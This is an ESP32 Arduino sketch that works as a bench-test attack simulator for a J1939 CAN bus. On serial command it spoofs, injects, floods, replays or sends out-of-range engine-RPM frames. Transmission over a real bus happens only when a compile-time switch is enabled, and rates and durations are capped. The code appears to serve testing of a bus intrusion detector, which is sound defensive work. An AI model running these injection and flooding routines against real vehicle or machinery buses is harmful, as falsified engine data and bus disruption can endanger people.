/*
 * CIRCUIT - ESP32 #2: Attacker / Fault-Injection Simulator
 *
 * Runs controlled bench-test transmissions on Bus A selected over Serial:
 *   0           -> stop active test immediately
 *   1 <sec>     -> wrong-identity spoof (EEC1 from SA 0x31)
 *   2 <sec>     -> right-identity injection (extra EEC1 from SA 0x00)
 *   3 <sec> [f] -> flood at configurable fps (default 300 fps, hard-capped)
 *   4 <sec>     -> out-of-bounds value (EEC1 RPM = 4500.0 > 3500.0 bound)
 *   5 <sec>     -> replay-like repeated byte-identical EEC1 frame
 *   r <fps>     -> set default flood rate (1..1000 fps)
 *
 * Compile-time CAN switch:
 *   - CAN_ENABLED 0 (default): prints labelled frames to Serial only.
 *     Note: At >= 300 fps with CAN_ENABLED 0, 115200 baud UART TX can throttle
 *     output; raise SERIAL_BAUD to 921600 if full-rate Serial logging is needed.
 *   - CAN_ENABLED 1: transmits frames using the ESP32 TWAI driver.
 *     Assumes ESP32 Arduino Core 3.0.x (ESP-IDF v5.x) with "driver/twai.h".
 *
 * NOTE: Copy/sync shared/j1939_defs.h into this sketch folder before building
 * by running: python tools/sync_shared.py
 */

#include <Arduino.h>
#include <stdlib.h>
#include "j1939_defs.h"

/* Set to 1 when CAN transceiver hardware is connected. */
#ifndef CAN_ENABLED
#define CAN_ENABLED 0
#endif

#if CAN_ENABLED
#include "driver/twai.h"
static const gpio_num_t CAN_TX_PIN = GPIO_NUM_5;
static const gpio_num_t CAN_RX_PIN = GPIO_NUM_4;
#endif

static const unsigned long SERIAL_BAUD      = 115200UL;
static const uint32_t      DEFAULT_DUR_S    = 10UL;
static const uint32_t      MAX_DURATION_S   = 3600UL;
static const uint32_t      DEFAULT_FLOOD_FPS = 300UL;
static const uint32_t      MAX_FLOOD_FPS    = 1000UL;  /* Hard cap */

enum AttackTest {
    TEST_NONE   = 0,
    TEST_SPOOF  = 1,
    TEST_INJECT = 2,
    TEST_FLOOD  = 3,
    TEST_OOB    = 4,
    TEST_REPLAY = 5
};

static AttackTest g_active_test     = TEST_NONE;
static uint32_t   g_test_start_ms   = 0;
static uint32_t   g_test_dur_ms     = 0;
static uint32_t   g_last_tx_us      = 0;
static uint32_t   g_tx_interval_us  = 20000UL;
static uint32_t   g_flood_fps       = DEFAULT_FLOOD_FPS;

static uint8_t    g_replay_payload[8];
static uint32_t   g_replay_id       = 0;

static char       g_cmd_buf[48];
static size_t     g_cmd_len         = 0;

static const char *test_name(AttackTest test) {
    switch (test) {
        case TEST_SPOOF:  return "TEST1_SPOOF_SA31";
        case TEST_INJECT: return "TEST2_INJECT_SA00";
        case TEST_FLOOD:  return "TEST3_FLOOD";
        case TEST_OOB:    return "TEST4_OOB_VALUE";
        case TEST_REPLAY: return "TEST5_REPLAY";
        default:          return "IDLE";
    }
}

static uint32_t clamp_fps(long fps) {
    if (fps < 1L) return 1UL;
    if ((uint32_t)fps > MAX_FLOOD_FPS) return MAX_FLOOD_FPS;
    return (uint32_t)fps;
}

static uint32_t clamp_duration_s(long sec) {
    if (sec < 1L) return 1UL;
    if ((uint32_t)sec > MAX_DURATION_S) return MAX_DURATION_S;
    return (uint32_t)sec;
}

static void print_frame(const char *label, uint32_t can_id, const uint8_t payload[8],
                        float decoded_rpm) {
    char hex_bytes[24];
    snprintf(hex_bytes, sizeof(hex_bytes),
             "%02X %02X %02X %02X %02X %02X %02X %02X",
             payload[0], payload[1], payload[2], payload[3],
             payload[4], payload[5], payload[6], payload[7]);

    Serial.printf("[%s] ID=0x%08lX DATA=[%s] EEC1_RPM=%.2f rpm\n",
                  label, (unsigned long)can_id, hex_bytes, (double)decoded_rpm);
}

static void emit_frame(const char *label, uint32_t can_id, const uint8_t payload[8]) {
#if CAN_ENABLED
    twai_message_t tx_msg = {};
    tx_msg.identifier       = can_id;
    tx_msg.extd             = 1;
    tx_msg.rtr              = 0;
    tx_msg.data_length_code = J1939_FRAME_DLC;
    memcpy(tx_msg.data, payload, J1939_FRAME_DLC);

    esp_err_t err = twai_transmit(&tx_msg, pdMS_TO_TICKS(2));
    if (err != ESP_OK) {
        Serial.printf("[%s][TWAI_ERR] ID=0x%08lX err=0x%x\n",
                      label, (unsigned long)can_id, (unsigned int)err);
    }
#else
    print_frame(label, can_id, payload, j1939_decode_eec1(payload));
#endif
}

static void stop_active_test() {
    if (g_active_test != TEST_NONE) {
        Serial.printf("#MARK STOP %s\n", test_name(g_active_test));
        g_active_test = TEST_NONE;
    }
}

static void start_test(AttackTest test, uint32_t duration_s, uint32_t fps_override) {
    stop_active_test();

    g_active_test   = test;
    g_test_start_ms = millis();
    g_test_dur_ms   = duration_s * 1000UL;
    g_last_tx_us    = micros();

    switch (test) {
        case TEST_SPOOF:
            /* Nominal EEC1 period (20 ms), wrong source address 0x31 */
            g_tx_interval_us = J1939_PERIOD_EEC1_MS * 1000UL;
            break;
        case TEST_INJECT:
            /* Extra EEC1 frames from SA 0x00 every 10 ms (100 fps) */
            g_tx_interval_us = 10000UL;
            break;
        case TEST_FLOOD: {
            uint32_t fps = (fps_override > 0UL) ? clamp_fps((long)fps_override) : g_flood_fps;
            g_flood_fps      = fps;
            g_tx_interval_us = 1000000UL / fps;
            Serial.printf("#FLOOD_RATE %lu fps (hard cap %lu fps)\n",
                          (unsigned long)fps, (unsigned long)MAX_FLOOD_FPS);
            break;
        }
        case TEST_OOB:
            /* Out-of-bounds RPM from SA 0x00 every 50 ms */
            g_tx_interval_us = 50000UL;
            break;
        case TEST_REPLAY:
            /* Byte-identical EEC1 frame repeated at nominal 20 ms period */
            g_tx_interval_us = J1939_PERIOD_EEC1_MS * 1000UL;
            g_replay_id      = j1939_build_id(J1939_PRIO_EEC1, J1939_PGN_EEC1, J1939_SA_VEHICLE_ECU);
            j1939_encode_eec1(g_replay_payload, 1800.0f);
            break;
        default:
            g_active_test = TEST_NONE;
            return;
    }

    Serial.printf("#MARK START %s duration=%lus\n",
                  test_name(g_active_test), (unsigned long)duration_s);
}

static void send_test_frame() {
    uint8_t  payload[8];
    uint32_t id = 0;
    const char *label = test_name(g_active_test);

    switch (g_active_test) {
        case TEST_SPOOF:
            id = j1939_build_id(J1939_PRIO_EEC1, J1939_PGN_EEC1, J1939_SA_ATTACKER_SPOOF);
            j1939_encode_eec1(payload, 2500.0f);
            emit_frame(label, id, payload);
            break;

        case TEST_INJECT:
            id = j1939_build_id(J1939_PRIO_EEC1, J1939_PGN_EEC1, J1939_SA_VEHICLE_ECU);
            j1939_encode_eec1(payload, 3100.0f);
            emit_frame(label, id, payload);
            break;

        case TEST_FLOOD:
            id = j1939_build_id(J1939_PRIO_EEC1, J1939_PGN_EEC1, J1939_SA_ATTACKER_SPOOF);
            j1939_encode_eec1(payload, 3000.0f);
            emit_frame(label, id, payload);
            break;

        case TEST_OOB:
            /* 4500.0 rpm exceeds J1939_MAX_RPM (3500.0 rpm) */
            id = j1939_build_id(J1939_PRIO_EEC1, J1939_PGN_EEC1, J1939_SA_VEHICLE_ECU);
            j1939_encode_eec1(payload, 4500.0f);
            emit_frame(label, id, payload);
            break;

        case TEST_REPLAY:
            emit_frame(label, g_replay_id, g_replay_payload);
            break;

        default:
            break;
    }
}

static void process_command(const char *line) {
    /* Skip leading whitespace */
    while (*line == ' ' || *line == '\t') {
        line++;
    }
    if (*line == '\0') {
        return;
    }

    if (line[0] == 'r' || line[0] == 'R') {
        long new_fps = strtol(line + 1, NULL, 10);
        if (new_fps > 0) {
            g_flood_fps = clamp_fps(new_fps);
            Serial.printf("#FLOOD_RATE_SET %lu fps\n", (unsigned long)g_flood_fps);
        } else {
            Serial.println("#ERR usage: r <fps>");
        }
        return;
    }

    char *endptr = NULL;
    long test_id = strtol(line, &endptr, 10);
    if (endptr == line) {
        Serial.printf("#ERR unknown command: %s\n", line);
        return;
    }

    if (test_id == 0L) {
        stop_active_test();
        Serial.println("#IDLE");
        return;
    }

    if (test_id < 1L || test_id > 5L) {
        Serial.println("#ERR test id must be 0..5");
        return;
    }

    uint32_t dur_s = DEFAULT_DUR_S;
    uint32_t fps_override = 0UL;

    if (*endptr != '\0') {
        char *end2 = NULL;
        long parsed_dur = strtol(endptr, &end2, 10);
        if (end2 != endptr) {
            dur_s = clamp_duration_s(parsed_dur);
            if (*end2 != '\0') {
                char *end3 = NULL;
                long parsed_fps = strtol(end2, &end3, 10);
                if (end3 != end2 && parsed_fps > 0L) {
                    fps_override = clamp_fps(parsed_fps);
                }
            }
        }
    }

    start_test((AttackTest)test_id, dur_s, fps_override);
}

static void handle_serial_input() {
    while (Serial.available() > 0) {
        char ch = (char)Serial.read();

        /* Allow single-key '0' stop even without a trailing newline */
        if (g_cmd_len == 0 && ch == '0') {
            stop_active_test();
            Serial.println("#IDLE");
            continue;
        }

        if (ch == '\n' || ch == '\r') {
            if (g_cmd_len > 0) {
                g_cmd_buf[g_cmd_len] = '\0';
                process_command(g_cmd_buf);
                g_cmd_len = 0;
            }
        } else if (g_cmd_len + 1 < sizeof(g_cmd_buf)) {
            g_cmd_buf[g_cmd_len++] = ch;
        }
    }
}

void setup() {
    Serial.begin(SERIAL_BAUD);
    delay(200);

#if CAN_ENABLED
    /* ESP32 Arduino Core 3.0.x (ESP-IDF v5.x) TWAI initialization at 250 kbit/s */
    twai_general_config_t g_config = TWAI_GENERAL_CONFIG_DEFAULT(CAN_TX_PIN, CAN_RX_PIN, TWAI_MODE_NORMAL);
    twai_timing_config_t  t_config = TWAI_TIMING_CONFIG_250KBITS();
    twai_filter_config_t  f_config = TWAI_FILTER_CONFIG_ACCEPT_ALL();

    if (twai_driver_install(&g_config, &t_config, &f_config) == ESP_OK &&
        twai_start() == ESP_OK) {
        Serial.printf("#TWAI STARTED 250kbps TX=%d RX=%d\n", (int)CAN_TX_PIN, (int)CAN_RX_PIN);
    } else {
        Serial.println("#TWAI INIT FAILED");
    }
#else
    Serial.println("#CAN_ENABLED=0 (Serial simulation mode only)");
#endif

    Serial.println("#CIRCUIT ESP32 #2 Attacker Simulator ready.");
    Serial.println("#Commands: '<test 1-5> <sec>', '3 <sec> [fps]', 'r <fps>', '0' stop");
    Serial.println("#Tests: 1=spoof(0x31) 2=inject(0x00) 3=flood 4=oob 5=replay");
}

void loop() {
    handle_serial_input();

    if (g_active_test == TEST_NONE) {
        return;
    }

    uint32_t now_ms = millis();
    if ((uint32_t)(now_ms - g_test_start_ms) >= g_test_dur_ms) {
        stop_active_test();
        return;
    }

    uint32_t now_us = micros();
    if ((uint32_t)(now_us - g_last_tx_us) >= g_tx_interval_us) {
        g_last_tx_us += g_tx_interval_us;
        if ((uint32_t)(now_us - g_last_tx_us) >= g_tx_interval_us) {
            g_last_tx_us = now_us;
        }
        send_test_frame();
    }
}
